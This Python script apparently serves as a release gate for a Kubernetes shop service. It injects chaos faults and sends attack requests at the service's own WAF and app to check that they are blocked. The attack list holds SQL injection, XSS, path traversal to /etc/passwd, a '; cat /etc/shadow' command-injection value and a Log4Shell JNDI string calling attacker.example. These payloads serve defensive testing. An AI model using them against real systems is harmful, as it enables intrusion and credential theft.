"""Release gate: break the platform on purpose, attack it, and prove it heals and defends itself.

Every scenario injects a real fault into the running cluster while customer-like traffic flows
through the WAF, then measures:
  * time to detect  - fault injected -> the platform noticed (alert / Kubernetes)
  * time to recover - fault injected -> customers are fine again
  * availability    - share of customer requests that succeeded during the scenario
The release is blocked unless every scenario passes. Results are written to evidence/.
"""
from __future__ import annotations

import json
import os
import random
import statistics
import subprocess
import sys
import threading
import time
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from pathlib import Path

import httpx

ROOT = Path(__file__).resolve().parents[1]
EVIDENCE = ROOT / "evidence"
STORE = os.environ.get("STORE_URL", "http://localhost:8080")
PROM = os.environ.get("PROM_URL", "http://localhost:9090")
NS = "shop"


# ---------------------------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------------------------
def kubectl(*args, check=True, timeout=120) -> str:
    r = subprocess.run(["kubectl", *args], capture_output=True, text=True, timeout=timeout)
    if check and r.returncode != 0:
        raise RuntimeError(f"kubectl {' '.join(args)}: {r.stderr.strip()}")
    return (r.stdout + r.stderr).strip()


def kjson(*args):
    return json.loads(kubectl(*args, "-o", "json"))


def utcnow() -> datetime:
    return datetime.now(timezone.utc)


def iso(dt: datetime) -> str:
    return dt.isoformat(timespec="seconds")


def shop_pods() -> list[dict]:
    pods = kjson("get", "pods", "-n", NS, "-l", "app=shop-api")["items"]
    return [p for p in pods if p["metadata"].get("deletionTimestamp") is None]


def ready_replicas() -> int:
    d = kjson("get", "deployment", "shop-api", "-n", NS)
    return d["status"].get("readyReplicas", 0) or 0


def desired_replicas() -> int:
    return kjson("get", "deployment", "shop-api", "-n", NS)["spec"]["replicas"]


def exec_in_pod(pod: str, path: str) -> str:
    """Call a fault-injection endpoint from inside the pod (the chaos token never leaves the cluster)."""
    code = ("import os,urllib.request;r=urllib.request.Request('http://127.0.0.1:8000" + path + "',method='POST',"
            "headers={'x-chaos-token':os.environ['CHAOS_TOKEN']});print(urllib.request.urlopen(r,timeout=60).read().decode())")
    return kubectl("exec", "-n", NS, pod, "-c", "shop-api", "--", "python", "-c", code, check=False, timeout=90)


def prom(query: str) -> float | None:
    try:
        r = httpx.get(f"{PROM}/api/v1/query", params={"query": query}, timeout=10).json()
        res = r["data"]["result"]
        return float(res[0]["value"][1]) if res else None
    except Exception:  # noqa: BLE001
        return None


def incidents() -> list[dict]:
    out = kubectl("get", "--raw", f"/api/v1/namespaces/{NS}/services/remediator:8080/proxy/incidents", check=False)
    try:
        return json.loads(out)
    except json.JSONDecodeError:
        return []


def wait_for(cond, timeout: float, interval: float = 1.0):
    """Poll until cond() returns something truthy; return (value, seconds) or (None, None) on timeout."""
    start = time.monotonic()
    while time.monotonic() - start < timeout:
        try:
            v = cond()
        except Exception:  # noqa: BLE001
            v = None
        if v:
            return v, time.monotonic() - start
        time.sleep(interval)
    return None, None


def wait_stable(timeout=240):
    def ok():
        return ready_replicas() >= desired_replicas() >= 3 and len(shop_pods()) == desired_replicas()
    wait_for(ok, timeout, 2)


# ---------------------------------------------------------------------------------------------
# customer traffic: runs for the whole gate, through the WAF, like real shoppers
# ---------------------------------------------------------------------------------------------
class Traffic:
    def __init__(self, rps: float = 12):
        self.rps = rps
        self.log: list[tuple[float, int, float]] = []          # (time, status, seconds)
        self._stop = threading.Event()
        self._extra = threading.Event()

    def start(self):
        threading.Thread(target=self._run, daemon=True).start()

    def stop(self):
        self._stop.set()

    def _one(self, client):
        u = random.random()
        t0 = time.monotonic()
        try:
            if u < 0.55:
                r = client.get(f"{STORE}/products", params={"q": random.choice(["", "usb", "watch", "stand"])})
            elif u < 0.85:
                r = client.get(f"{STORE}/products/{random.randint(1, 6)}")
            else:
                r = client.post(f"{STORE}/orders", json={"product_id": random.randint(1, 6), "quantity": 1})
            status = r.status_code
        except httpx.HTTPError:
            status = 0
        self.log.append((time.time(), status, time.monotonic() - t0))

    def _run(self):
        with httpx.Client(timeout=5, headers={"user-agent": "Mozilla/5.0 (gate customer traffic)"}) as c:
            while not self._stop.is_set():
                threading.Thread(target=self._one, args=(c,), daemon=True).start()
                time.sleep(1 / self.rps)

    def window(self, since: float, until: float | None = None):
        until = until or time.time()
        return [x for x in self.log if since <= x[0] <= until]

    def availability(self, since: float, until: float | None = None) -> float:
        w = self.window(since, until)
        if not w:
            return 100.0
        ok = sum(1 for _, s, _ in w if 0 < s < 500)          # 4xx are normal business answers; 5xx/timeouts are failures
        return round(100 * ok / len(w), 2)

    def error_rate(self, seconds: float) -> float:
        w = self.window(time.time() - seconds)
        return 100 * sum(1 for _, s, _ in w if s >= 500 or s == 0) / max(len(w), 1)


@dataclass
class Result:
    name: str
    category: str
    description: str
    passed: bool = False
    injected_at: str = ""
    detected_after_s: float | None = None
    detected_by: str = ""
    action: str = ""
    recovered_after_s: float | None = None
    availability_pct: float | None = None
    details: dict = field(default_factory=dict)
    limits: dict = field(default_factory=dict)


# ---------------------------------------------------------------------------------------------
# self-healing scenarios
# ---------------------------------------------------------------------------------------------
def incident_for(alert: str, after: datetime, target: str | None = None):
    for i in incidents():
        if i["alert"] == alert and i["detected_at"] >= iso(after) and (target is None or i["target"] == target):
            if i.get("action_at"):
                return i
    return None


def secs(a: str, b: datetime) -> float:
    return round((datetime.fromisoformat(a) - b).total_seconds(), 1)


def scenario_crash(traffic: Traffic) -> Result:
    r = Result("Process crash", "self-healing", "A store pod's process dies suddenly.",
               limits={"recover_s": 90, "availability_pct": 97})
    pod = shop_pods()[0]
    name = pod["metadata"]["name"]
    restarts = pod["status"]["containerStatuses"][0]["restartCount"]
    t0, s0 = utcnow(), time.time()
    exec_in_pod(name, "/chaos/crash")
    r.injected_at = iso(t0)
    _, det = wait_for(lambda: kjson("get", "pod", name, "-n", NS)["status"]["containerStatuses"][0]["restartCount"] > restarts, 60, 0.5)
    r.detected_after_s, r.detected_by = (round(det, 1) if det else None), "Kubernetes (process exit)"
    _, rec = wait_for(lambda: ready_replicas() >= desired_replicas() and
                      kjson("get", "pod", name, "-n", NS)["status"]["containerStatuses"][0]["ready"], 120, 0.5)
    r.recovered_after_s = round(rec, 1) if rec else None
    r.action = "Kubernetes restarted the container; other replicas kept serving"
    time.sleep(5)
    r.availability_pct = traffic.availability(s0)
    r.passed = bool(rec and rec <= r.limits["recover_s"] and r.availability_pct >= r.limits["availability_pct"])
    return r


def scenario_memory_leak(traffic: Traffic) -> Result:
    r = Result("Memory leak", "self-healing", "One pod starts leaking 2 MB of memory per second.",
               limits={"detect_s": 120, "recover_s": 180, "availability_pct": 97})
    name = shop_pods()[0]["metadata"]["name"]
    t0, s0 = utcnow(), time.time()
    exec_in_pod(name, "/chaos/leak?mb_per_second=2")
    r.injected_at = iso(t0)
    inc, _ = wait_for(lambda: incident_for("ShopMemoryLeak", t0, name), r.limits["detect_s"] + 30, 2)
    if inc:
        r.detected_after_s, r.detected_by = secs(inc["detected_at"], t0), "Prometheus alert -> autopilot"
        r.action = inc["action"]
        _, rec = wait_for(lambda: name not in [p["metadata"]["name"] for p in shop_pods()]
                          and ready_replicas() >= desired_replicas(), 180, 1)
        r.recovered_after_s = round(time.time() - s0, 1) if rec is not None else None
    oom = kubectl("get", "events", "-n", NS, "--field-selector", f"involvedObject.name={name}", check=False)
    r.details["killed_for_memory_first"] = "OOMKill" in oom
    time.sleep(5)
    r.availability_pct = traffic.availability(s0)
    r.passed = bool(inc and inc["action_result"] == "success" and r.recovered_after_s
                    and r.detected_after_s <= r.limits["detect_s"] and r.recovered_after_s <= r.limits["recover_s"]
                    and r.availability_pct >= r.limits["availability_pct"] and not r.details["killed_for_memory_first"])
    return r


def scenario_disk(traffic: Traffic) -> Result:
    r = Result("Disk filling up", "self-healing", "A runaway temp file fills 40 MB of a pod's 64 MB data volume.",
               limits={"detect_s": 90, "recover_s": 150, "availability_pct": 99})
    name = shop_pods()[0]["metadata"]["name"]
    t0, s0 = utcnow(), time.time()
    exec_in_pod(name, "/chaos/disk?mb=40")
    r.injected_at = iso(t0)
    inc, _ = wait_for(lambda: incident_for("ShopDiskFilling", t0, name), r.limits["detect_s"] + 30, 2)
    if inc:
        r.detected_after_s, r.detected_by = secs(inc["detected_at"], t0), "Prometheus alert -> autopilot"
        r.action = inc["action"]
        q = f'max(shop_data_used_bytes{{pod="{name}"}} / shop_data_capacity_bytes{{pod="{name}"}})'
        _, rec = wait_for(lambda: (v := prom(q)) is not None and v < 0.5, 120, 2)
        r.recovered_after_s = round(time.time() - s0, 1) if rec is not None else None
    r.availability_pct = traffic.availability(s0)
    r.passed = bool(inc and inc["action_result"] == "success" and r.recovered_after_s
                    and r.detected_after_s <= r.limits["detect_s"] and r.recovered_after_s <= r.limits["recover_s"]
                    and r.availability_pct >= r.limits["availability_pct"])
    return r


def scenario_bad_release(traffic: Traffic) -> Result:
    r = Result("Bad release", "self-healing", "A new version that fails 30% of requests is deployed.",
               limits={"detect_s": 120, "recover_s": 240})
    t0, s0 = utcnow(), time.time()
    kubectl("set", "env", "deployment/shop-api", "-n", NS, "FAULT_ERROR_RATE=0.3", "APP_VERSION=v2-faulty")
    r.injected_at = iso(t0)
    inc, _ = wait_for(lambda: incident_for("ShopHighErrorRate", t0), r.limits["detect_s"] + 60, 2)
    if inc:
        r.detected_after_s, r.detected_by = secs(inc["detected_at"], t0), "Prometheus alert -> autopilot"
        r.action = inc["action"]
        kubectl("rollout", "status", "deployment/shop-api", "-n", NS, "--timeout=180s", check=False, timeout=200)

        def healthy():
            env = kjson("get", "deployment", "shop-api", "-n", NS)["spec"]["template"]["spec"]["containers"][0].get("env", [])
            rolled_back = not any(e["name"] == "FAULT_ERROR_RATE" for e in env)
            return rolled_back and traffic.error_rate(15) < 1
        _, rec = wait_for(healthy, 200, 2)
        r.recovered_after_s = round(time.time() - s0, 1) if rec is not None else None
    w = traffic.window(s0)
    r.details["customer_requests_failed"] = sum(1 for _, s, _ in w if s >= 500 or s == 0)
    r.availability_pct = traffic.availability(s0)
    r.passed = bool(inc and inc["action_result"] == "success" and r.recovered_after_s
                    and r.detected_after_s <= r.limits["detect_s"] and r.recovered_after_s <= r.limits["recover_s"])
    if not r.passed:                                     # leave the platform clean for the next scenario
        kubectl("rollout", "undo", "deployment/shop-api", "-n", NS, check=False)
    return r


def scenario_traffic_spike(traffic: Traffic) -> Result:
    r = Result("Traffic spike", "self-healing", "A flash sale sends a burst of expensive recommendation requests.",
               limits={"scale_out_s": 150, "availability_pct": 95})
    start_replicas = desired_replicas()
    stop = threading.Event()
    lat: list[tuple[float, float]] = []

    def hammer():
        with httpx.Client(timeout=10, headers={"user-agent": "Mozilla/5.0 (flash sale)"}) as c:
            while not stop.is_set():
                t = time.monotonic()
                try:
                    c.get(f"{STORE}/recommendations/{random.randint(1, 6)}")
                except httpx.HTTPError:
                    pass
                lat.append((time.time(), time.monotonic() - t))

    t0, s0 = utcnow(), time.time()
    r.injected_at = iso(t0)
    workers = [threading.Thread(target=hammer, daemon=True) for _ in range(6)]
    for w in workers:
        w.start()
    _, det = wait_for(lambda: desired_replicas() > start_replicas, r.limits["scale_out_s"], 2)
    r.detected_after_s = round(det, 1) if det else None
    r.detected_by = "CPU metrics -> HorizontalPodAutoscaler"
    time.sleep(60)
    peak = desired_replicas()
    early = [x for t, x in lat if t < s0 + 30]
    late = [x for t, x in lat if t > time.time() - 30]
    stop.set()
    r.action = f"scaled from {start_replicas} to {peak} replicas"
    r.details = {"start_replicas": start_replicas, "peak_replicas": peak, "requests": len(lat),
                 "p95_first_30s_s": round(statistics.quantiles(early, n=20)[18], 2) if len(early) > 20 else None,
                 "p95_last_30s_s": round(statistics.quantiles(late, n=20)[18], 2) if len(late) > 20 else None}
    lat_incidents = [i for i in incidents() if i["alert"] == "ShopHighLatency" and i["detected_at"] >= iso(t0)]
    if lat_incidents:
        r.details["autopilot"] = lat_incidents[0]["action"]
    r.recovered_after_s = r.detected_after_s
    r.availability_pct = traffic.availability(s0)
    r.passed = bool(det and peak > start_replicas and r.availability_pct >= r.limits["availability_pct"])
    return r


# ---------------------------------------------------------------------------------------------
# self-defending scenarios
# ---------------------------------------------------------------------------------------------
ATTACKS = [
    ("SQL injection", "GET", "/products?q=' OR 1=1 --", None, {}),
    ("SQL injection (UNION)", "GET", "/products?q=x' UNION SELECT name, sql FROM sqlite_master --", None, {}),
    ("Cross-site scripting", "GET", "/products?q=<script>alert(document.cookie)</script>", None, {}),
    ("Path traversal", "GET", "/products/%2e%2e/%2e%2e/%2e%2e/etc/passwd", None, {}),
    ("Command injection", "POST", "/orders", '{"product_id": 1, "quantity": 1, "note": "; cat /etc/shadow"}',
     {"content-type": "application/json"}),
    ("Vulnerability scanner", "GET", "/products", None, {"user-agent": "sqlmap/1.8.2#stable (https://sqlmap.org)"}),
    ("Log4Shell probe", "GET", "/products", None, {"x-api-version": "${jndi:ldap://attacker.example/a}"}),
]
LEGIT = [("GET", "/products?q=usb-c hub"), ("GET", "/products?q=phone's charger"), ("GET", "/products/3"),
         ("POST", "/orders"), ("GET", "/recommendations/2")]


def send(client, method, url, body, headers):
    h = {"user-agent": "Mozilla/5.0", **headers}
    return client.request(method, url, content=body, headers=h) if body else client.request(method, url, headers=h)


def blocked_by(resp) -> str:
    if resp.status_code == 400:
        return "WAF (rejected as malformed)"         # nginx refuses the request before any rule or app sees it
    if resp.status_code not in (403, 429):
        return "not blocked"
    try:
        return resp.json().get("blocked_by", "waf") if "json" in resp.headers.get("content-type", "") else "WAF"
    except ValueError:
        return "WAF"


def scenario_attacks() -> list[Result]:
    results = []
    pf = subprocess.Popen(["kubectl", "port-forward", "-n", NS, "svc/shop-api", "18000:8000"],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(4)
    try:
        with httpx.Client(timeout=10) as c:
            for name, method, path, body, headers in ATTACKS:
                edge = send(c, method, STORE + path, body, headers)
                app = send(c, method, "http://127.0.0.1:18000" + path, body, headers)   # bypassing the WAF
                r = Result(f"Attack: {name}", "self-defending", f"{method} {path[:70]}")
                r.details = {"through_waf": edge.status_code, "blocked_at_edge_by": blocked_by(edge),
                             "direct_to_app": app.status_code, "blocked_in_app_by": blocked_by(app)}
                r.passed = edge.status_code in (400, 403, 429) and app.status_code in (400, 403, 404, 429)
                r.action = f"edge: {r.details['blocked_at_edge_by']} ({edge.status_code}); app: {app.status_code}"
                results.append(r)

            codes = [c.post(f"{STORE}/login", json={"email": "victim@example.com", "password": f"guess{i}"},
                            headers={"user-agent": "Mozilla/5.0", "x-forwarded-for": "203.0.113.7"}).status_code
                     for i in range(8)]
            r = Result("Attack: Password guessing", "self-defending", "8 rapid login attempts from one address")
            r.details = {"status_codes": codes}
            r.passed = codes.count(429) >= 3 and 200 not in codes
            r.action = f"blocked after {codes.index(429) if 429 in codes else '-'} attempts (HTTP 429)"
            results.append(r)

            fp = []
            for method, path in LEGIT:
                resp = (c.post(STORE + path, json={"product_id": 2, "quantity": 1}, headers={"user-agent": "Mozilla/5.0"})
                        if method == "POST" else c.get(STORE + path, headers={"user-agent": "Mozilla/5.0"}))
                fp.append((f"{method} {path}", resp.status_code))
            r = Result("Normal shoppers are not blocked", "self-defending", "Real-looking requests through the WAF")
            r.details = {"requests": dict(fp)}
            r.passed = all(s in (200, 201) for _, s in fp)
            r.action = "no false positives" if r.passed else "false positive"
            results.append(r)
    finally:
        pf.terminate()
    return results


def scenario_policies() -> list[Result]:
    results = []
    for f in sorted((ROOT / "k8s" / "scenarios").glob("bad-*.yaml")):
        out = kubectl("apply", "-f", str(f), check=False)
        refused = "denied" in out or "forbidden" in out.lower() or "violates" in out
        r = Result(f"Policy: {f.stem.replace('bad-', '').replace('-', ' ')}", "policy",
                   f"Deploying a workload with {f.stem.replace('bad-', '').replace('-', ' ')}")
        r.passed = refused
        r.action = "refused at admission" if refused else "ADMITTED"
        r.details = {"message": next((ln.strip() for ln in out.splitlines() if "denied" in ln or "violat" in ln or "forbidden" in ln.lower()),
                                     out[-300:])[:400]}
        if not refused:
            kubectl("delete", "-f", str(f), "--ignore-not-found", check=False)
        results.append(r)
    return results


# ---------------------------------------------------------------------------------------------
def environment() -> dict:
    charts = subprocess.run(["helm", "list", "-A", "-o", "json"], capture_output=True, text=True).stdout
    ver = json.loads(kubectl("version", "-o", "json", check=False) or "{}")
    return {"kubernetes": ver.get("serverVersion", {}).get("gitVersion"),
            "charts": {c["name"]: c["chart"] for c in json.loads(charts or "[]")},
            "images": sorted({c["image"] for p in kjson("get", "pods", "-n", NS)["items"] for c in p["spec"]["containers"]}),
            "git_sha": os.environ.get("GITHUB_SHA", "local")[:12]}


def main() -> int:
    EVIDENCE.mkdir(exist_ok=True)
    started = utcnow()
    wait_stable()
    traffic = Traffic()
    traffic.start()
    time.sleep(20)                                        # warm-up: baseline metrics for the alert rules
    results: list[Result] = []
    results += scenario_policies()
    results += scenario_attacks()
    for fn in (scenario_crash, scenario_memory_leak, scenario_disk, scenario_bad_release, scenario_traffic_spike):
        print(f"--- {fn.__name__}", flush=True)
        try:
            results.append(fn(traffic))
        except Exception as exc:  # noqa: BLE001
            results.append(Result(fn.__name__, "self-healing", "scenario error", details={"error": str(exc)}))
        print(json.dumps(asdict(results[-1]), indent=1), flush=True)
        wait_stable()
        kubectl("patch", "hpa", "shop-api", "-n", NS, "-p", '{"spec":{"minReplicas":3}}', check=False)
        time.sleep(20)
    traffic.stop()

    out = {"run_at": iso(started), "duration_s": round((utcnow() - started).total_seconds()),
           "passed": all(r.passed for r in results), "scenarios": [asdict(r) for r in results],
           "incidents": incidents(), "customer_requests": len(traffic.log),
           "overall_availability_pct": traffic.availability(started.timestamp()), "environment": environment()}
    (EVIDENCE / "latest.json").write_text(json.dumps(out, indent=2))
    hist = EVIDENCE / "history.jsonl"
    with hist.open("a") as f:
        f.write(json.dumps({k: out[k] for k in ("run_at", "passed", "duration_s", "overall_availability_pct")} |
                           {"failed": [s["name"] for s in out["scenarios"] if not s["passed"]]}) + "\n")
    print(f"\nGATE {'PASSED' if out['passed'] else 'FAILED'}: "
          f"{sum(r.passed for r in results)}/{len(results)} scenarios, availability {out['overall_availability_pct']}%")
    return 0 if out["passed"] else 1


if __name__ == "__main__":
    sys.exit(main())
